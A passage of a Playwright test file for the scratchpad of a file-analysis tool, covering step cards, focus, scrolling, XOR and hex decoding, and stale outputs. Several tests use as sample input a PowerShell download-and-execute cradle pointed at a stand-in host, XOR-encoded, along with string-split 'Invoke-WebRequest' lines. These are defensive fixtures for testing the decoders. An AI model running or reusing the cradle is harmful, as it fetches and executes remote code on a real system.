// ════════════════════════════════════════════════════════════════════════════
// scratchpad.spec.ts — the scratchpad (src/app/app-scratchpad.js): text
// pasted in, steps added and their outputs shown; a selection sent from a
// viewer; Auto laying Loupe's layers down as steps; a hand edit that the
// next steps run on; a decoded PE opened in the analyser with the way
// back to the scratchpad, chain intact; and a large input that leaves the
// page responsive.
// ════════════════════════════════════════════════════════════════════════════

import { test, expect, Page } from '@playwright/test';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { gotoBundle, REPO_ROOT } from '../helpers/playwright-helpers';

async function drop(page: Page, rel: string): Promise<void> {
  const b64 = fs.readFileSync(path.join(REPO_ROOT, rel)).toString('base64');
  await page.evaluate(async ({ b64, name }) => {
    const bin = atob(b64);
    const u8 = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i);
    const dt = new DataTransfer();
    dt.items.add(new File([u8], name, { lastModified: 1 }));
    for (const t of ['dragenter', 'dragover', 'drop']) {
      window.dispatchEvent(new DragEvent(t, { bubbles: true, cancelable: true, dataTransfer: dt }));
    }
    await new Promise(r => setTimeout(r, 0));
    await (window as any).__loupeTest.waitForIdle();
  }, { b64, name: path.basename(rel) });
  await settle(page);
}

async function settle(page: Page): Promise<void> {
  await page.waitForFunction(() => {
    const a = (window as any).app;
    return !a._openInnerFileInFlight && !a._scratchRunP
      && !(a._scratchTimers && a._scratchTimers.size)
      && document.getElementById('loading')!.classList.contains('hidden');
  });
  await page.evaluate(() => (window as any).__loupeTest.waitForIdle());
}

// The text of step `n`'s output (1-based), as the card shows it.
async function stepText(page: Page, n: number): Promise<string> {
  return page.evaluate((n) => {
    const card = document.querySelectorAll('#scratch-root .sp-step')[n - 1];
    if (!card) return '';
    const ta = card.querySelector('.sp-out textarea') as HTMLTextAreaElement | null;
    if (ta) return ta.value;
    const pre = card.querySelector('.sp-out pre');
    return pre ? pre.textContent || '' : '';
  }, n);
}

// Select `needle` in the shown viewer (its text may be split over many
// highlighted spans) and let the selection chips appear.
async function selectInViewer(page: Page, needle: string): Promise<string> {
  return page.evaluate((needle) => {
    const root = document.getElementById('page-container')!;
    const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
    const nodes: Text[] = [];
    let all = '';
    const starts: number[] = [];
    while (walker.nextNode()) {
      const t = walker.currentNode as Text;
      starts.push(all.length);
      nodes.push(t);
      all += t.data;
    }
    const at = all.indexOf(needle);
    if (at < 0) return '';
    const find = (pos: number): [Text, number] => {
      let i = 0;
      while (i + 1 < nodes.length && starts[i + 1] <= pos) i++;
      return [nodes[i], pos - starts[i]];
    };
    const [sn, so] = find(at);
    // The end: the node the last character is in.
    const last = find(at + needle.length - 1);
    const en = last[0], eo = last[1] + 1;
    const range = document.createRange();
    range.setStart(sn, so);
    range.setEnd(en, eo);
    const sel = window.getSelection()!;
    sel.removeAllRanges();
    sel.addRange(range);
    document.dispatchEvent(new Event('selectionchange'));
    return sel.toString();
  }, needle);
}

async function openScratchpad(page: Page): Promise<void> {
  await page.click('#btn-open');
  await page.click('[data-open-id="open-scratchpad"]');
  await expect(page.locator('#scratch-root .scratchpad')).toBeVisible();
}

async function addStep(page: Page, query: string): Promise<void> {
  await page.click('#scratch-root .sp-add');
  await page.fill('.sp-picker-search', query);
  await page.keyboard.press('Enter');
  await settle(page);
}

// A scratchpad with an input of `lines` lines (3: cards short enough
// for one to be wholly in the column wherever it is scrolled) and `n`
// Reverse steps after it, each card marked (`__k`, its position now) so
// that a test can tell whether it is still the same element later.
async function recipeOf(page: Page, n: number, lines = 3): Promise<void> {
  await openScratchpad(page);
  await page.evaluate(({ n, lines }) => {
    const app = (window as any).app;
    const s = app._scratchCurrent;
    const text = Array.from({ length: lines }, (_, i) => `$v${i} = 'Inv' + 'oke' + '-Web' + 'Req' + 'uest' # line ${i}`);
    app._scratchSetInput(s, { text: text.join('\n') });
    for (let i = 0; i < n; i++) app._scratchAddStep(s, 'reverse', {}, { index: s.recipe.steps.length });
  }, { n, lines });
  await settle(page);
  await page.evaluate(() => {
    document.querySelectorAll('#scratch-root .sp-step').forEach((el, k) => { (el as any).__k = k; });
  });
}

// The marks of the step cards, in their order on screen (-1: a card
// built since the marks were set).
async function cardMarks(page: Page): Promise<number[]> {
  return page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step'))
    .map(el => ((el as any).__k == null ? -1 : (el as any).__k)));
}

// Where focus is: the mark of the step card it is in (-1 for the input
// card, null outside any card), whether it is inside the scratchpad, and
// the element's tag.
async function focusAt(page: Page): Promise<{ card: number | null; inside: boolean; tag: string }> {
  return page.evaluate(() => {
    const a = document.activeElement as HTMLElement | null;
    const card = a && a.closest('.sp-card');
    return {
      card: !card ? null : card.classList.contains('sp-input-card') ? -1 : ((card as any).__k ?? -2),
      inside: !!(a && a.closest('#scratch-root .scratchpad')),
      tag: a ? a.tagName : '',
    };
  });
}

const mainScroll = (page: Page) => page.evaluate(() => document.querySelector('#scratch-root .sp-main')!.scrollTop);

// The first step card whose top is at least `from` px below the top of
// the column, and that is wholly inside it (so that a click on it does
// not scroll the column).
async function visibleCard(page: Page, from: number): Promise<number> {
  return page.evaluate((from) => {
    const m = document.querySelector('#scratch-root .sp-main')!.getBoundingClientRect();
    const cards = Array.from(document.querySelectorAll('#scratch-root .sp-step'));
    return cards.findIndex(c => {
      const r = c.getBoundingClientRect();
      return r.top >= m.top + from && r.bottom <= m.bottom;
    });
  }, from);
}

test.describe('scratchpad', () => {
  test.beforeEach(async ({ page }) => { await gotoBundle(page); });

  test('a step removed by its button: the column, the other cards and focus stay; Alt+N still works', async ({ page }) => {
    await recipeOf(page, 9);
    // A height set by hand (the resize grip writes it inline) on step 2.
    await page.evaluate(() => {
      (document.querySelectorAll('#scratch-root .sp-step')[1].querySelector('.sp-out textarea') as HTMLElement).style.height = '400px';
      document.querySelector('#scratch-root .sp-main')!.scrollTop = 600;
    });
    expect(await mainScroll(page)).toBe(600);
    const k = await visibleCard(page, 150);
    expect(k).toBeGreaterThan(1);
    const topsAbove = () => page.evaluate((k) => Array.from(document.querySelectorAll('#scratch-root .sp-step')).slice(0, k)
      .map(c => Math.round(c.getBoundingClientRect().top)), k);
    const above = await topsAbove();
    await page.locator('#scratch-root .sp-step').nth(k).locator('.sp-remove').click();
    await settle(page);
    expect(await mainScroll(page)).toBe(600);
    expect(await topsAbove()).toEqual(above);
    expect(await cardMarks(page)).toEqual([0, 1, 2, 3, 4, 5, 6, 7, 8].filter(m => m !== k));
    expect(await page.evaluate(() => (document.querySelectorAll('#scratch-root .sp-step')[1].querySelector('.sp-out textarea') as HTMLElement).style.height)).toBe('400px');
    // Focus is on the card that took the removed one's place.
    expect(await focusAt(page)).toEqual({ card: k + 1, inside: true, tag: 'SECTION' });
    // The scratchpad's keys work straight away.
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker')).toBeVisible();
    expect(await mainScroll(page)).toBe(600);
  });

  test('the last step removed: focus goes to the one before it, then to the input', async ({ page }) => {
    await recipeOf(page, 2);
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-remove').click();
    await settle(page);
    expect(await focusAt(page)).toEqual({ card: 0, inside: true, tag: 'SECTION' });
    await page.locator('#scratch-root .sp-step').nth(0).locator('.sp-remove').click();
    await settle(page);
    expect(await focusAt(page)).toEqual({ card: -1, inside: true, tag: 'SECTION' });
  });

  test('a step moved: the other cards stay, with their hand-set heights; focus stays with the moved card', async ({ page }) => {
    await recipeOf(page, 4);
    await page.evaluate(() => {
      (document.querySelectorAll('#scratch-root .sp-step')[0].querySelector('.sp-out textarea') as HTMLElement).style.height = '333px';
    });
    // Watch which cards leave the column, if only for a moment.
    await page.evaluate(() => {
      const w = window as any;
      w.__moved = [];
      new MutationObserver((recs) => {
        for (const r of recs) r.removedNodes.forEach(n => w.__moved.push((n as any).__k));
      }).observe(document.querySelector('#scratch-root .sp-steps')!, { childList: true });
    });
    await page.locator('#scratch-root .sp-step').nth(2).locator('button[aria-label="Move step up"]').click();
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, 2, 1, 3]);
    expect(await page.evaluate(() => (document.querySelectorAll('#scratch-root .sp-step')[0].querySelector('.sp-out textarea') as HTMLElement).style.height)).toBe('333px');
    // The card that has focus is not the one taken out and put back.
    expect(await page.evaluate(() => (window as any).__moved)).toEqual([1]);
    expect(await focusAt(page)).toEqual({ card: 2, inside: true, tag: 'BUTTON' });
    // From the keyboard, on the card: it moves, and keeps focus.
    await page.locator('#scratch-root .sp-step').nth(1).focus();
    await page.keyboard.press('Alt+Shift+ArrowDown');
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, 1, 2, 3]);
    expect(await focusAt(page)).toEqual({ card: 2, inside: true, tag: 'SECTION' });
    expect(await page.evaluate(() => (window as any).__moved)).toEqual([1, 1]);
    // Numbers and their labels follow the order.
    expect(await page.locator('#scratch-root .sp-step .sp-num').allTextContents()).toEqual(['1', '2', '3', '4']);
    expect(await page.locator('#scratch-root .sp-step').nth(2).locator('.sp-toggle input').getAttribute('aria-label')).toBe('Step 3 on');
    expect(await page.locator('#scratch-root .sp-step').nth(2).locator('.sp-out textarea').getAttribute('aria-label')).toBe('Output of step 3');
  });

  test('an XOR candidate taken: that card is rebuilt, the others stay with their hand-set heights', async ({ page }) => {
    await openScratchpad(page);
    const secret = "IEX (New-Object Net.WebClient).DownloadString('http://paste.example.invalid/a.ps1')";
    const hex = Buffer.from(secret).map(b => b ^ 0x4a).toString('hex');
    await page.locator('#scratch-root .sp-input-card textarea').fill(hex);
    await settle(page);
    await addStep(page, 'from hex');
    await addStep(page, 'xor brute');
    await addStep(page, 'reverse');
    await page.evaluate(() => {
      document.querySelectorAll('#scratch-root .sp-step').forEach((el, k) => { (el as any).__k = k; });
      (document.querySelector('#scratch-root .sp-input-card .sp-out textarea') as HTMLElement).style.height = '210px';
      (document.querySelectorAll('#scratch-root .sp-step')[2].querySelector('.sp-out textarea') as HTMLElement).style.height = '250px';
    });
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-cand', { hasText: '0x4a' }).click();
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, -1, 2]);
    expect(await page.locator('#scratch-root .sp-step').nth(1).getAttribute('data-op')).toBe('xor');
    expect(await stepText(page, 2)).toBe(secret);
    expect(await page.evaluate(() => (document.querySelector('#scratch-root .sp-input-card .sp-out textarea') as HTMLElement).style.height)).toBe('210px');
    expect(await page.evaluate(() => (document.querySelectorAll('#scratch-root .sp-step')[2].querySelector('.sp-out textarea') as HTMLElement).style.height)).toBe('250px');
    expect((await focusAt(page)).inside).toBe(true);
  });

  test('Esc in the picker gives focus back; Alt+N opens it again', async ({ page }) => {
    await recipeOf(page, 2);
    await page.locator('#scratch-root .sp-step').nth(0).focus();
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker-search')).toBeFocused();
    await page.keyboard.press('Escape');
    await expect(page.locator('#scratch-root .sp-picker')).toHaveCount(0);
    expect(await focusAt(page)).toEqual({ card: 0, inside: true, tag: 'SECTION' });
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker')).toBeVisible();
  });

  test('a step added at the end is scrolled into view, whole when it fits', async ({ page }) => {
    await recipeOf(page, 4);
    await page.locator('#scratch-root .sp-step').nth(3).locator('.sp-card-head').click({ position: { x: 300, y: 10 } });
    await page.evaluate(() => { document.querySelector('#scratch-root .sp-main')!.scrollTop = 0; });
    await addStep(page, 'reverse');
    const at = await page.evaluate(() => {
      const m = document.querySelector('#scratch-root .sp-main')!.getBoundingClientRect();
      const cards = document.querySelectorAll('#scratch-root .sp-step');
      const c = cards[cards.length - 1].getBoundingClientRect();
      return { n: cards.length, top: c.top, bottom: c.bottom, height: c.height, mTop: m.top, mBottom: m.bottom };
    });
    expect(at.n).toBe(5);
    expect(at.height).toBeLessThan(at.mBottom - at.mTop);
    expect(at.top).toBeGreaterThanOrEqual(at.mTop);
    expect(at.bottom).toBeLessThanOrEqual(at.mBottom);
    expect(await stepText(page, 5)).not.toBe('');
  });

  test('Open in analyser and back keeps the column\'s scroll and focus', async ({ page }) => {
    await recipeOf(page, 9);
    await page.evaluate(() => { document.querySelector('#scratch-root .sp-main')!.scrollTop = 600; });
    const k = await visibleCard(page, 100);
    expect(k).toBeGreaterThan(0);
    // From the keyboard: focus on the step's Open button, then Enter.
    await page.evaluate((k) => {
      const card = document.querySelectorAll('#scratch-root .sp-step')[k];
      const open = card.querySelector('.sp-out-bar .sp-open') as HTMLElement;
      (open as any).__open = true;
      open.focus({ preventScroll: true });
    }, k);
    expect(await mainScroll(page)).toBe(600);
    await page.keyboard.press('Enter');
    await settle(page);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(false);
    await page.locator('#breadcrumbs .crumb').first().click();
    await settle(page);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(true);
    expect(await mainScroll(page)).toBe(600);
    expect(await page.evaluate(() => !!(document.activeElement as any).__open)).toBe(true);
    expect(await focusAt(page)).toEqual({ card: k, inside: true, tag: 'BUTTON' });
  });

  test('a workspace switch and back keeps the column\'s scroll, focus and the selection', async ({ page }) => {
    await recipeOf(page, 9);
    await page.evaluate(() => { document.querySelector('#scratch-root .sp-main')!.scrollTop = 600; });
    const k = await visibleCard(page, 100);
    expect(k).toBeGreaterThan(0);
    await page.locator('#scratch-root .sp-step').nth(k).locator('.sp-out textarea').evaluate((el: HTMLTextAreaElement) => {
      el.focus({ preventScroll: true });
      el.setSelectionRange(3, 10);
    });
    const scroll = await mainScroll(page);
    // A second scratchpad from the Open menu, then the first again from the
    // workspace menu.
    await openScratchpad(page);
    await settle(page);
    expect(await page.locator('#scratch-root .sp-step').count()).toBe(0);
    await page.click('#btn-ws');
    await page.locator('.ws-tile', { has: page.locator('.ws-tile-name', { hasText: /^Scratchpad$/ }) }).locator('.ws-tile-open').click();
    await settle(page);
    expect(await page.locator('#scratch-root .sp-step').count()).toBe(9);
    expect(await mainScroll(page)).toBe(scroll);
    expect(await focusAt(page)).toEqual({ card: k, inside: true, tag: 'TEXTAREA' });
    expect(await page.evaluate(() => {
      const ta = document.activeElement as HTMLTextAreaElement;
      return [ta.selectionStart, ta.selectionEnd];
    })).toEqual([3, 10]);
  });

  // ── Outputs: height, the foot, stale results, "needs" ────────────────

  test('a box fits its text up to 16 lines: 61 lines typed into the input, and a 200 KB line, are at the cap', async ({ page }) => {
    await openScratchpad(page);
    const ta = page.locator('#scratch-root .sp-input-card .sp-out textarea');
    // Height of `lines` lines of this box, by its own computed style.
    const px = (lines: number) => ta.evaluate((el, lines) => {
      const cs = getComputedStyle(el);
      const n = (k: string) => parseFloat((cs as any)[k]) || 0;
      return lines * n('lineHeight') + n('paddingTop') + n('paddingBottom') + n('borderTopWidth') + n('borderBottomWidth');
    }, lines);
    const height = () => ta.evaluate(el => el.getBoundingClientRect().height);
    // Empty, it has room to paste into.
    expect(Math.abs(await height() - await px(5))).toBeLessThan(1);
    const script = Array.from({ length: 61 }, (_, i) => `$v${i} = 'Inv' + 'oke' + '-Web' + 'Req' + 'uest' # line ${i}`).join('\n');
    await ta.focus();
    await page.keyboard.insertText(script);
    await settle(page);
    expect(await ta.inputValue()).toBe(script);
    expect(Math.abs(await height() - await px(16))).toBeLessThan(1);
    // Six lines: six lines high.
    await ta.fill(script.split('\n').slice(0, 6).join('\n'));
    await settle(page);
    expect(Math.abs(await height() - await px(6))).toBeLessThan(1);
    // One line of 200 KB.
    await ta.fill('A'.repeat(200 * 1024));
    await settle(page);
    expect(Math.abs(await height() - await px(16))).toBeLessThan(1);
    // A step's output follows the same rule.
    await addStep(page, 'reverse');
    const out = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-out textarea');
    expect(Math.abs(await out.evaluate(el => el.getBoundingClientRect().height) - await px(16))).toBeLessThan(1);
  });

  test('clicking into another card moves no card', async ({ page }) => {
    await recipeOf(page, 4, 30);
    await page.evaluate(() => { document.querySelector('#scratch-root .sp-main')!.scrollTop = 0; });
    const tops = () => page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-card'))
      .map(c => Math.round(c.getBoundingClientRect().top)));
    const before = await tops();
    // Step 1 is not the current card: press in its output.
    expect(await page.locator('#scratch-root .sp-step').nth(0).evaluate(el => el.classList.contains('is-current'))).toBe(false);
    const box = (await page.locator('#scratch-root .sp-step').nth(0).locator('.sp-out textarea').boundingBox())!;
    await page.mouse.move(box.x + 100, box.y + 20);
    await page.mouse.down();
    expect(await tops()).toEqual(before);
    await page.mouse.up();
    await settle(page);
    expect(await page.locator('#scratch-root .sp-step').nth(0).evaluate(el => el.classList.contains('is-current'))).toBe(true);
    expect(await tops()).toEqual(before);
    // And back to the input card.
    await page.locator('#scratch-root .sp-input-card .sp-card-head').click();
    await settle(page);
    expect(await tops()).toEqual(before);
  });

  test('a selection: its actions are in the foot under the text, which does not move; the foot sticks while it is there', async ({ page }) => {
    await recipeOf(page, 3, 30);
    const card = page.locator('#scratch-root .sp-step').nth(1);
    const ta = card.locator('.sp-out textarea');
    // The card's top a little above the bottom of the column: its foot is
    // below the column's edge.
    await page.evaluate(() => {
      const main = document.querySelector('#scratch-root .sp-main')!;
      const c = document.querySelectorAll('#scratch-root .sp-step')[1];
      main.scrollTop += c.getBoundingClientRect().top - (main.getBoundingClientRect().bottom - 200);
    });
    const at = () => ta.evaluate(el => Math.round(el.getBoundingClientRect().top));
    const foot = () => card.locator('.sp-out-bar').evaluate((el) => {
      const m = document.querySelector('#scratch-root .sp-main')!.getBoundingClientRect();
      return { bottom: Math.round(el.getBoundingClientRect().bottom), mBottom: Math.round(m.bottom) };
    });
    const top0 = await at();
    const f0 = await foot();
    expect(f0.bottom).toBeGreaterThan(f0.mBottom);
    await ta.evaluate((el: HTMLTextAreaElement) => { el.focus({ preventScroll: true }); el.setSelectionRange(5, 40); el.dispatchEvent(new Event('select')); });
    const bar = card.locator('.sp-out-bar .sp-selbar');
    await expect(bar).toBeVisible();
    await expect(bar).toContainText('35 chars');
    expect(await at()).toBe(top0);
    // The foot is on screen, at the column's bottom edge.
    const f1 = await foot();
    expect(f1.bottom).toBeLessThanOrEqual(f1.mBottom);
    await expect(card.locator('.sp-step-status')).toBeHidden();
    // The selection collapses (no event of the page's own): the actions go.
    await ta.evaluate((el: HTMLTextAreaElement) => el.setSelectionRange(7, 7));
    await expect(bar).toBeHidden();
    await expect(card.locator('.sp-step-status')).toBeVisible();
    expect(await at()).toBe(top0);
    expect((await foot()).bottom).toBe(f0.bottom);
    // Selected again, then focus goes to another card: they go.
    await ta.evaluate((el: HTMLTextAreaElement) => { el.focus({ preventScroll: true }); el.setSelectionRange(5, 40); el.dispatchEvent(new Event('select')); });
    await expect(bar).toBeVisible();
    await page.locator('#scratch-root .sp-step').nth(0).focus();
    await expect(page.locator('#scratch-root .sp-selbar')).toBeHidden();
    // "Decode with…" keeps them while its picker is open; Esc gives the
    // selection back with them.
    await ta.evaluate((el: HTMLTextAreaElement) => { el.focus({ preventScroll: true }); el.setSelectionRange(5, 40); el.dispatchEvent(new Event('select')); });
    await bar.locator('button', { hasText: 'Decode with' }).click();
    await expect(page.locator('#scratch-root .sp-picker-search')).toBeFocused();
    await expect(bar).toBeVisible();
    await page.keyboard.press('Escape');
    await settle(page);
    await expect(ta).toBeFocused();
    await expect(bar).toBeVisible();
    expect(await ta.evaluate((el: HTMLTextAreaElement) => [el.selectionStart, el.selectionEnd])).toEqual([5, 40]);
  });

  test('XOR with no key needs one: no red, nothing failed, the field marked; a bad key is a failure', async ({ page }) => {
    await openScratchpad(page);
    const secret = "IEX (New-Object Net.WebClient).DownloadString('http://paste.example.invalid/a.ps1')";
    await page.locator('#scratch-root .sp-input-card textarea').fill(Buffer.from(secret).map(b => b ^ 0x4a).toString('hex'));
    await settle(page);
    await addStep(page, 'from hex');
    await addStep(page, 'xor');
    await addStep(page, 'reverse');
    const xor = page.locator('#scratch-root .sp-step').nth(1);
    const key = xor.locator('.sp-param-text input');
    await expect(xor).not.toHaveClass(/is-error/);
    await expect(xor.locator('.sp-step-status')).toHaveText('Needs a key.');
    await expect(key).toHaveClass(/is-needed/);
    await expect(page.locator('#scratch-root .sp-status-line')).not.toContainText('failed');
    await expect(page.locator('#scratch-root .sp-step').nth(2).locator('.sp-step-status')).toContainText('Waiting for step 2');
    // A key that is not hex: that is a failure.
    await key.fill('zz');
    await settle(page);
    await expect(xor).toHaveClass(/is-error/);
    await expect(key).not.toHaveClass(/is-needed/);
    await expect(page.locator('#scratch-root .sp-status-line')).toContainText('1 failed');
    await key.fill('4a');
    await settle(page);
    await expect(xor).not.toHaveClass(/is-error/);
    expect(await stepText(page, 2)).toBe(secret);
    await expect(page.locator('#scratch-root .sp-status-line')).not.toContainText('failed');
  });

  test('a step in error: the cards after it keep their heights and their last text, read-only', async ({ page }) => {
    await openScratchpad(page);
    const secret = "IEX (New-Object Net.WebClient).DownloadString('http://paste.example.invalid/a.ps1')\n".repeat(4);
    await page.locator('#scratch-root .sp-input-card textarea').fill(Buffer.from(secret).map(b => b ^ 0x4a).toString('hex'));
    await settle(page);
    await addStep(page, 'from hex');
    await addStep(page, 'xor');
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-param-text input').fill('4a');
    await settle(page);
    await addStep(page, 'reverse');
    await addStep(page, 'case');
    const state = () => page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(c => {
      const ta = c.querySelector('.sp-out textarea') as HTMLTextAreaElement | null;
      const r = c.getBoundingClientRect();
      return {
        height: Math.round(r.height), top: Math.round(r.top),
        text: ta ? ta.value : null, readOnly: ta ? ta.readOnly : null,
        stale: c.classList.contains('is-stale'),
        copy: (c.querySelector('.sp-out-bar .sp-btn') as HTMLButtonElement).disabled,
      };
    }));
    await page.evaluate(() => { document.querySelector('#scratch-root .sp-main')!.scrollTop = 0; });
    const ok = await state();
    expect(ok.map(c => c.stale)).toEqual([false, false, false, false]);
    expect(ok[3].text).toBe(secret.split('').reverse().join('').toLowerCase());
    // Step 2 fails. (The key is typed without scrolling the column.)
    const key = (v: string) => page.locator('#scratch-root .sp-step').nth(1).locator('.sp-param-text input').evaluate((el: HTMLInputElement, v) => {
      el.value = v;
      el.dispatchEvent(new Event('input', { bubbles: true }));
    }, v);
    await key('4g');
    await settle(page);
    const bad = await state();
    await expect(page.locator('#scratch-root .sp-step').nth(1)).toHaveClass(/is-error/);
    for (const k of [2, 3]) {
      expect(bad[k].height).toBe(ok[k].height);
      expect(bad[k].text).toBe(ok[k].text);
      expect(bad[k].readOnly).toBe(true);
      expect(bad[k].stale).toBe(true);
      expect(bad[k].copy).toBe(true);
    }
    // Step 2's own output stays where it was, stale.
    expect(bad[1].text).toBe(ok[1].text);
    expect(bad[1].stale).toBe(true);
    expect(bad.slice(0, 2).map(c => c.top)).toEqual(ok.slice(0, 2).map(c => c.top));
    // No selection actions on a stale output.
    await page.locator('#scratch-root .sp-step').nth(2).locator('.sp-out textarea').evaluate((el: HTMLTextAreaElement) => {
      el.focus({ preventScroll: true }); el.setSelectionRange(1, 9); el.dispatchEvent(new Event('select'));
    });
    await expect(page.locator('#scratch-root .sp-selbar')).toBeHidden();
    await page.locator('#scratch-root .sp-step').nth(2).focus();
    // Fixed: the results come back in place, editable.
    await key('4a');
    await settle(page);
    const back = await state();
    const noTop = (cs: any[]) => cs.map(({ top, ...c }) => c);
    expect(noTop(back)).toEqual(noTop(ok));
  });

  test('a run is asked for: each step it runs again is stale until its result comes, and nothing reads the old one', async ({ page }) => {
    await openScratchpad(page);
    const old = 'http://old.example.invalid/a  aGVsbG8gd29ybGQgdGhpcyBpcyBhIHRlc3Qgb2YgYmFzZTY0IHRleHQ=';
    await page.evaluate((text) => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text }); }, old);
    await settle(page);
    await addStep(page, 'reverse');
    await addStep(page, 'reverse');
    expect(await stepText(page, 2)).toBe(old);
    await expect(page.locator('#scratch-root .sp-ioc-val', { hasText: 'old.example.invalid' })).toBeVisible();
    // What Copy gives, and the boxes, marked to tell whether they stay.
    await page.evaluate(() => {
      const app = (window as any).app;
      (window as any).__copied = [];
      app._copyToClipboard = (t: string) => { (window as any).__copied.push(t); };
      document.querySelectorAll('#scratch-root .sp-step .sp-out textarea').forEach((el, k) => { (el as any).__box = k; });
    });
    // A selection in step 2's output, with its actions.
    const ta2 = page.locator('#scratch-root .sp-step').nth(1).locator('.sp-out textarea');
    await ta2.evaluate((el: HTMLTextAreaElement) => { el.focus({ preventScroll: true }); el.setSelectionRange(30, 60); el.dispatchEvent(new Event('select')); });
    await expect(page.locator('#scratch-root .sp-selbar')).toBeVisible();
    // The state of the cards, and what Copy, Auto, the side panel and the
    // selection's "Base64" do, in the same task as the change, before any
    // step of the run has a result.
    const during = (how: string) => page.evaluate((how) => {
      const app = (window as any).app, s = app._scratchCurrent;
      const NEW = 'nothing to see here';
      if (how === 'run') app._scratchSetInput(s, { text: NEW });
      else {
        const ta = document.querySelector('#scratch-root .sp-input-card textarea') as HTMLTextAreaElement;
        ta.value = NEW;
        ta.dispatchEvent(new Event('input', { bubbles: true }));
      }
      const cards = Array.from(document.querySelectorAll('#scratch-root .sp-step'));
      const state = cards.map((c) => {
        const ta = c.querySelector('.sp-out textarea') as HTMLTextAreaElement;
        const copy = c.querySelector('.sp-out-bar > .sp-btn') as HTMLButtonElement;
        return { stale: c.classList.contains('is-stale'), readOnly: ta.readOnly, copyOff: copy.disabled, box: (ta as any).__box, text: ta.value.slice(0, 10) };
      });
      (window as any).__copied.length = 0;
      for (const c of cards) (c.querySelector('.sp-out-bar > .sp-btn') as HTMLButtonElement).click();
      app._scratchCopy(s, 1);
      const copied = (window as any).__copied.slice();
      const output = app._scratchOutput(s, 1);
      const sideStale = s.els.side.classList.contains('is-stale');
      app._scratchSide(s);
      const sideIocs = Array.from(s.els.side.querySelectorAll('.sp-ioc-val')).map(e => e.textContent);
      const steps = s.recipe.steps.length;
      const b64 = Array.from(document.querySelectorAll('#scratch-root .sp-selbar button')).find(b => b.textContent === 'Base64') as HTMLButtonElement;
      b64.click();
      app._scratchApplySel(s, 'from-base64', {}, 'replace');
      app._scratchAuto(s);
      return { state, copied, output, sideStale, sideIocs, selbar: !document.querySelector('#scratch-root .sp-selbar')!.classList.contains('hidden'), added: s.recipe.steps.length - steps };
    }, how);
    for (const how of ['run', 'typing']) {
      // Step 2, whose output has the selection, is the current card.
      expect(await page.evaluate(() => (window as any).app._scratchCurrent.current)).toBe(1);
      const d = await during(how);
      expect(d.state).toEqual([
        { stale: true, readOnly: true, copyOff: true, box: 0, text: old.split('').reverse().join('').slice(0, 10) },
        { stale: true, readOnly: true, copyOff: true, box: 1, text: old.slice(0, 10) },
      ]);
      expect(d.copied).toEqual([]);
      expect(d.output).toBe(null);
      expect(d.sideStale).toBe(true);
      expect(d.sideIocs).toEqual([]);
      expect(d.selbar).toBe(false);
      expect(d.added).toBe(0);
      await settle(page);
      // The new results, in the same boxes; Auto added nothing.
      expect(await page.evaluate(() => (window as any).app._scratchCurrent.recipe.steps.map((st: any) => st.op))).toEqual(['reverse', 'reverse']);
      expect(await stepText(page, 2)).toBe('nothing to see here');
      expect(await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(c => {
        const ta = c.querySelector('.sp-out textarea') as HTMLTextAreaElement;
        return [c.classList.contains('is-stale'), ta.readOnly, (ta as any).__box];
      }))).toEqual([[false, false, 0], [false, false, 1]]);
      await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-out-bar > .sp-btn').first().click();
      expect(await page.evaluate(() => (window as any).__copied)).toEqual(['nothing to see here']);
      await expect(page.locator('#scratch-root .sp-ioc-val', { hasText: 'old.example.invalid' })).toHaveCount(0);
      // The old input back for the next round, and the selection.
      await page.evaluate((text) => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text }); }, old);
      await settle(page);
      await ta2.evaluate((el: HTMLTextAreaElement) => { el.focus({ preventScroll: true }); el.setSelectionRange(30, 60); el.dispatchEvent(new Event('select')); });
      await expect(page.locator('#scratch-root .sp-selbar')).toBeVisible();
    }
  });

  test('a hand edit being run keeps its box editable, and the edit typed on top of it lands once', async ({ page }) => {
    await openScratchpad(page);
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'abc def' }); });
    await settle(page);
    await addStep(page, 'reverse');
    await addStep(page, 'case');
    const ta = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-out textarea');
    // Two edits, the second typed before the run of the first reaches
    // step 1 (the run is asked for, and its first await not yet passed).
    const d = await ta.evaluate((el: HTMLTextAreaElement) => {
      const app = (window as any).app, s = app._scratchCurrent;
      const st = s.recipe.steps[0];
      el.focus();
      el.value = 'fed cbaX';
      el.dispatchEvent(new Event('input', { bubbles: true }));
      app._scratchEdit(s, st, el.value);
      const mid = { readOnly: el.readOnly, stale: el.closest('.sp-card')!.classList.contains('is-stale'),
        copyOff: (el.closest('.sp-card')!.querySelector('.sp-out-bar > .sp-btn') as HTMLButtonElement).disabled,
        next: document.querySelectorAll('#scratch-root .sp-step')[1].classList.contains('is-stale') };
      el.value = 'fed cbaXY';
      el.dispatchEvent(new Event('input', { bubbles: true }));
      app._scratchEdit(s, st, el.value);
      return mid;
    });
    expect(d).toEqual({ readOnly: false, stale: false, copyOff: true, next: true });
    await settle(page);
    expect(await stepText(page, 1)).toBe('fed cbaXY');
    expect(await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-out textarea').inputValue()).toBe('fed cbaxy');
  });

